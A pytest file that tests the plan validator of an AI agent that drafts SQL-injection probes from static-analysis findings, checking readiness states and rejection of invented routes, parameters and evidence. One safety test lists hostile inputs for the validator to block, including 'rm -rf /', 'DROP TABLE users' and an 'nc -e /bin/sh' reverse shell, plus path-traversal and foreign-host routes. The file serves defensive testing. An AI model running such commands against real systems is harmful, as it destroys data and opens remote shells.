"""Cross-reference, readiness, exploratory, and safety policy tests."""

from pathlib import Path

import pytest

from module_ai_agent.agents.generation import generate
from module_ai_agent.agents.reasoning import reason
from module_ai_agent.input.intake import SourceReader, build_context
from module_ai_agent.llm.providers import MockProvider
from module_ai_agent.schemas import CandidateEnvelope, HypothesisClaim, TestCase
from module_ai_agent.validation import PlanValidationError, validate_plan
from tests.module2.test_contracts import _envelope


def _parts(tmp_path: Path):
    """Build a complete static candidate with a known target."""
    report = _envelope()
    item = report["candidates"][0]
    item["analysis_status"] = "suspected"
    item["paths"][0]["complete"] = True
    item["evidence"] = [
        {"kind": "source", "file_path": "a.php", "line": 1},
        {"kind": "sink", "file_path": "a.php", "line": 2},
    ]
    item["entry_context"] = {
        "method": "GET",
        "route": "/test",
        "parameter": "id",
        "basis": "fixture route",
    }
    (tmp_path / "a.php").write_text("<?php\necho $id;", encoding="utf-8")
    context = build_context(
        CandidateEnvelope.model_validate(report).candidates[0], SourceReader(tmp_path)
    )
    analysis = reason(context, MockProvider())
    draft = generate(context, analysis, MockProvider())
    return context, analysis, draft


def test_ready_and_multi_probe_allowed(tmp_path: Path) -> None:
    """Complete evidence with 1 baseline and 1-3 probes earns ready status."""
    context, analysis, draft = _parts(tmp_path)
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "ready"
    assert plan.execution_status == "not_executed"

    draft.test_cases.append(
        TestCase(
            test_id="TEST-003",
            kind="security_probe",
            input={"id": "1 AND 1=1"},
            expected_observation="Compare boolean probe response with baseline",
            evidence_ids=["ev-001"],
        )
    )
    multi_plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert multi_plan.readiness == "ready"


def test_empty_paths_cannot_be_ready(tmp_path: Path) -> None:
    """An empty paths list must stay needs_context rather than ready."""
    context, analysis, draft = _parts(tmp_path)
    context.candidate.paths = []
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"


def test_missing_entry_basis_downgrades_to_needs_context(tmp_path: Path) -> None:
    """Entry context without basis downgrades to needs_context instead of failing."""
    context, analysis, draft = _parts(tmp_path)
    assert context.candidate.entry_context is not None
    context.candidate.entry_context.pop("basis")
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"
    assert any("basis" in item for item in plan.diagnostics)


def test_hallucinated_target_and_evidence(tmp_path: Path) -> None:
    """Reject invented routes and citations."""
    context, analysis, draft = _parts(tmp_path)
    draft.target.route = "/invented"
    with pytest.raises(PlanValidationError, match="route"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")
    draft.target.route = "/test"
    draft.test_cases[0].evidence_ids = ["ev-999"]
    with pytest.raises(PlanValidationError, match="evidence"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


def test_empty_case_input_rejected_and_empty_citations_not_ready(tmp_path: Path) -> None:
    """Reject empty input dicts and prevent zero-citation plans from becoming ready."""
    context, analysis, draft = _parts(tmp_path)
    draft.test_cases[0].input = {}
    with pytest.raises(PlanValidationError, match="known parameter"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")

    context2, analysis2, draft2 = _parts(tmp_path)
    draft2.test_cases[0].evidence_ids = []
    plan = validate_plan(
        context2, analysis2, draft2, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"

    context3, analysis3, draft3 = _parts(tmp_path)
    analysis3.supporting_evidence_ids = []
    plan3 = validate_plan(
        context3, analysis3, draft3, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan3.readiness == "needs_context"


@pytest.mark.parametrize(
    "payload",
    [
        "rm -rf /",
        "rm -fr /tmp",
        "DELETE FROM users;",
        "1; DROP/**/TABLE users",
        "pwsh -c whoami",
        "cmd /c dir",
        "ldap://attacker.invalid/a",
        "nc -e /bin/sh 1.2.3.4 4444",
    ],
)
def test_destructive_and_exfil_inputs_rejected(tmp_path: Path, payload: str) -> None:
    """Block destructive SQL/OS commands and external URI schemes."""
    context, analysis, draft = _parts(tmp_path)
    draft.test_cases[1].input = {"id": payload}
    with pytest.raises(PlanValidationError, match="safety"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


def test_ready_requires_probe(tmp_path: Path) -> None:
    """A known route alone cannot make an empty test plan ready."""
    context, analysis, draft = _parts(tmp_path)
    draft.test_cases = []
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"


def test_exploratory_ai_hypothesis_stays_needs_context_with_cases(tmp_path: Path) -> None:
    """Grounded AI-origin hypotheses stay needs_context and retain suggested cases."""
    context, analysis, draft = _parts(tmp_path)
    analysis = analysis.model_copy(
        update={"hypotheses": [HypothesisClaim(cwe="CWE-89", origin="ai")]}
    )
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"
    assert len(plan.test_cases) == 2
    assert any("Exploratory AI" in item for item in plan.diagnostics)


def test_validator_checks_reasoning_references(tmp_path: Path) -> None:
    """Direct validator calls cannot bypass evidence checks in the agent."""
    context, analysis, draft = _parts(tmp_path)
    analysis.supporting_evidence_ids = ["ev-999"]
    with pytest.raises(PlanValidationError, match="Reasoning cites unknown"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


@pytest.mark.parametrize("chosen_method", ["GET", "POST"])
def test_any_method_accepts_get_or_post_and_rejects_other(
    tmp_path: Path, chosen_method: str
) -> None:
    """When Module 1 emits method='ANY' (e.g., $_REQUEST), M2 accepts GET or POST."""
    context, analysis, draft = _parts(tmp_path)
    assert context.candidate.entry_context is not None
    context.candidate.entry_context["method"] = "ANY"
    draft.target.method = chosen_method
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "ready"
    assert plan.target.method == chosen_method

    draft.target.method = "ANY"
    with pytest.raises(PlanValidationError, match="GET or POST"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


def test_unsupported_language_routed_to_unsupported_readiness(tmp_path: Path) -> None:
    """Non-java/php languages load cleanly and route to readiness='unsupported'."""
    report = _envelope()
    item = report["candidates"][0]
    item["language"] = "ruby"
    item["analysis_status"] = "suspected"
    item["paths"][0]["complete"] = True
    item["evidence"] = [
        {"kind": "source", "file_path": "a.rb", "line": 1},
        {"kind": "sink", "file_path": "a.rb", "line": 2},
    ]
    item["anchor"]["file_path"] = "a.rb"
    (tmp_path / "a.rb").write_text("x = params[:id]\nsystem(x)\n", encoding="utf-8")
    candidate = CandidateEnvelope.model_validate(report).candidates[0]
    context = build_context(candidate, SourceReader(tmp_path))
    analysis = reason(context, MockProvider())
    draft = generate(context, analysis, MockProvider())
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.language == "ruby"
    assert plan.readiness == "unsupported"
    assert plan.test_cases == []
    assert any("Unsupported language" in d for d in plan.diagnostics)


def test_dynamic_parameter_bag_accepts_grounded_and_rejects_hallucinated(tmp_path: Path) -> None:
    """Dynamic parameter bags accept grounded parameters and reject hallucinated or invalid ones."""
    report = _envelope()
    item = report["candidates"][0]
    item["analysis_status"] = "suspected"
    item["paths"][0]["complete"] = True
    item["cwe_hypotheses"] = [{"cwe": "CWE-89", "score": None, "score_type": None}]
    item["evidence"] = [
        {
            "kind": "source",
            "file_path": "a.php",
            "line": 2,
            "expression": "$request->get_params()",
        },
        {
            "kind": "sink",
            "file_path": "a.php",
            "line": 4,
            "expression": "$wpdb->get_results($sql)",
        },
    ]
    item["entry_context"] = {
        "entry_type": "http",
        "method": "GET",
        "route": "/wp-json/demo/v1/items",
        "parameter": None,
        "parameter_mode": "dynamic",
        "parameter_candidates": ["filter_key"],
        "basis": "register_rest_route callback",
    }
    (tmp_path / "a.php").write_text(
        "<?php\n"
        "$params = $request->get_params();\n"
        "$sql = \"SELECT * FROM t WHERE k = '$filter_key' ORDER BY $sort_col\";\n"
        "$wpdb->get_results($sql);\n",
        encoding="utf-8",
    )
    context = build_context(
        CandidateEnvelope.model_validate(report).candidates[0], SourceReader(tmp_path)
    )
    analysis = reason(context, MockProvider())
    draft = generate(context, analysis, MockProvider())
    assert draft.target.parameter == "filter_key"
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "ready"
    assert plan.target.parameter == "filter_key"

    # Also accepts a parameter grounded in the source excerpt ($sort_col)
    draft.target.parameter = "sort_col"
    for case in draft.test_cases:
        case.input = {"sort_col": next(iter(case.input.values()))}
    plan_excerpt = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan_excerpt.readiness == "ready"

    # Rejects a hallucinated parameter not present in candidates or excerpts
    draft.target.parameter = "hallucinated_param"
    for case in draft.test_cases:
        case.input = {"hallucinated_param": "1"}
    with pytest.raises(PlanValidationError, match="parameter"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")

    # Rejects invalid parameter name syntax
    draft.target.parameter = "bad-param!"
    with pytest.raises(PlanValidationError, match="parameter"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


def test_readiness_distinguishes_needs_context_from_unsupported(tmp_path: Path) -> None:
    """Missing-context ML candidates in supported languages become needs_context."""
    (tmp_path / "a.php").write_text("<?php\nfunction helper($x) { return $x; }\n", encoding="utf-8")

    # Case 1: ML-only candidate in PHP with uncertain disposition -> needs_context
    report = _envelope()
    item = report["candidates"][0]
    item["anchor"]["granularity"] = "method"
    item["cwe_hypotheses"] = []
    item["signals"][0]["kind"] = "ml"
    item["evidence"] = []
    item["paths"] = []
    item["entry_context"] = None
    context = build_context(
        CandidateEnvelope.model_validate(report).candidates[0], SourceReader(tmp_path)
    )
    uncertain_provider = MockProvider(
        {
            "ReasoningResult": {
                "summary": (
                    "Missing entry context and static flow; no runtime verification performed"
                ),
                "observed_facts": [],
                "supporting_evidence_ids": [],
                "hypotheses": [],
                "assumptions": [],
                "uncertainties": ["No entry_context provided"],
                "missing_context": ["entry_context", "route"],
                "disposition": "uncertain",
            }
        }
    )
    analysis = reason(context, uncertain_provider)
    draft = generate(context, analysis, MockProvider())
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "needs_context"
    assert plan.test_cases == []

    # Case 2: Unsupported CWE class -> unsupported
    report2 = _envelope()
    item2 = report2["candidates"][0]
    item2["cwe_hypotheses"] = [{"cwe": "CWE-999", "score": None, "score_type": None}]
    item2["evidence"] = [{"kind": "sink", "file_path": "a.php", "line": 2}]
    context2 = build_context(
        CandidateEnvelope.model_validate(report2).candidates[0], SourceReader(tmp_path)
    )
    analysis2 = reason(context2, uncertain_provider)
    draft2 = generate(context2, analysis2, MockProvider())
    plan2 = validate_plan(
        context2, analysis2, draft2, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan2.readiness == "unsupported"
    assert plan2.test_cases == []


def test_branch_guarded_static_path_can_be_ready_while_unresolved_stays_needs_context(
    tmp_path: Path,
) -> None:
    """Conditional-branch-guarded static paths can reach ready; unresolved calls stay gated."""
    (tmp_path / "a.php").write_text(
        "<?php\n"
        "$params = $request->get_params();\n"
        "if ($showFlag) {\n"
        '    $wpdb->get_results("SELECT * FROM t WHERE k = \'$real_param\'");\n'
        "}\n",
        encoding="utf-8",
    )

    def _build(unresolved_reason: str):
        report = _envelope()
        item = report["candidates"][0]
        item["analysis_status"] = "incomplete"
        item["paths"] = [{"steps": [{"file_path": "a.php", "line": 4}], "complete": False}]
        item["unresolved"] = [{"reason": unresolved_reason, "file_path": "a.php", "line": 4}]
        item["cwe_hypotheses"] = [{"cwe": "CWE-89", "score": None, "score_type": None}]
        item["evidence"] = [
            {
                "kind": "source",
                "file_path": "a.php",
                "line": 2,
                "expression": "$request->get_params()",
            },
            {
                "kind": "sink",
                "file_path": "a.php",
                "line": 4,
                "expression": "$wpdb->get_results(...)",
            },
        ]
        item["entry_context"] = {
            "entry_type": "http",
            "method": "GET",
            "route": "/wp-json/demo/v1/filter",
            "parameter": None,
            "parameter_mode": "dynamic",
            "parameter_candidates": ["real_param"],
            "basis": "register_rest_route callback",
        }
        ctx = build_context(
            CandidateEnvelope.model_validate(report).candidates[0], SourceReader(tmp_path)
        )
        analysis = reason(ctx, MockProvider())
        draft = generate(ctx, analysis, MockProvider())
        plan = validate_plan(
            ctx, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
        )
        return analysis, plan

    branch_analysis, branch_plan = _build("conditional_branch_guard")
    assert branch_analysis.disposition == "plausible"
    assert branch_plan.readiness == "ready"
    assert branch_plan.target.parameter == "real_param"
    assert any("conditional-branch-guarded" in d for d in branch_plan.diagnostics)

    unresolved_analysis, unresolved_plan = _build("unresolved_call_or_limit")
    assert unresolved_analysis.disposition == "uncertain"
    assert unresolved_plan.readiness == "needs_context"


def test_route_trailing_slash_equivalence_and_canonicalization(tmp_path: Path) -> None:
    """Trailing-slash variants match safely and canonicalize to entry_context.route."""
    context, analysis, draft = _parts(tmp_path)
    assert context.candidate.entry_context is not None
    context.candidate.entry_context["route"] = "/wp-json/demo/v1/items/"
    draft.target.route = "/wp-json/demo/v1/items"
    plan = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan.readiness == "ready"
    assert plan.target.route == "/wp-json/demo/v1/items/"

    # Reverse direction: entry_context without trailing slash, draft with trailing slash
    context.candidate.entry_context["route"] = "/wp-json/demo/v1/items"
    draft.target.route = "/wp-json/demo/v1/items/"
    plan_rev = validate_plan(
        context, analysis, draft, provider="mock", model_id="m", prompt_version="v1"
    )
    assert plan_rev.readiness == "ready"
    assert plan_rev.target.route == "/wp-json/demo/v1/items"

    # Root "/" must never match an empty string
    context.candidate.entry_context["route"] = "/"
    draft.target.route = ""
    with pytest.raises(PlanValidationError, match="generated=''"):
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")


@pytest.mark.parametrize(
    "bad_route",
    [
        "/wp-json/demo/v1/other",
        "/wp-json/demo/v1/items?x=1",
        "/wp-json/demo/v1/items#frag",
        "/wp-json/demo/v1/../items",
        "/wp-json/demo/v1/%2e%2e/items",
        "http://localhost/wp-json/demo/v1/items",
        "//evil.invalid/wp-json/demo/v1/items",
        "/wp-json/demo/v1/items\n",
    ],
)
def test_route_strict_rejection_and_diagnostic_details(tmp_path: Path, bad_route: str) -> None:
    """Reject foreign paths, queries, fragments, traversal, schemes, and include route details."""
    context, analysis, draft = _parts(tmp_path)
    assert context.candidate.entry_context is not None
    expected_route = "/wp-json/demo/v1/items/"
    context.candidate.entry_context["route"] = expected_route
    draft.target.route = bad_route
    with pytest.raises(PlanValidationError) as exc_info:
        validate_plan(context, analysis, draft, provider="mock", model_id="m", prompt_version="v1")
    message = str(exc_info.value)
    assert "generated=" in message
    assert f"expected={expected_route!r}" in message
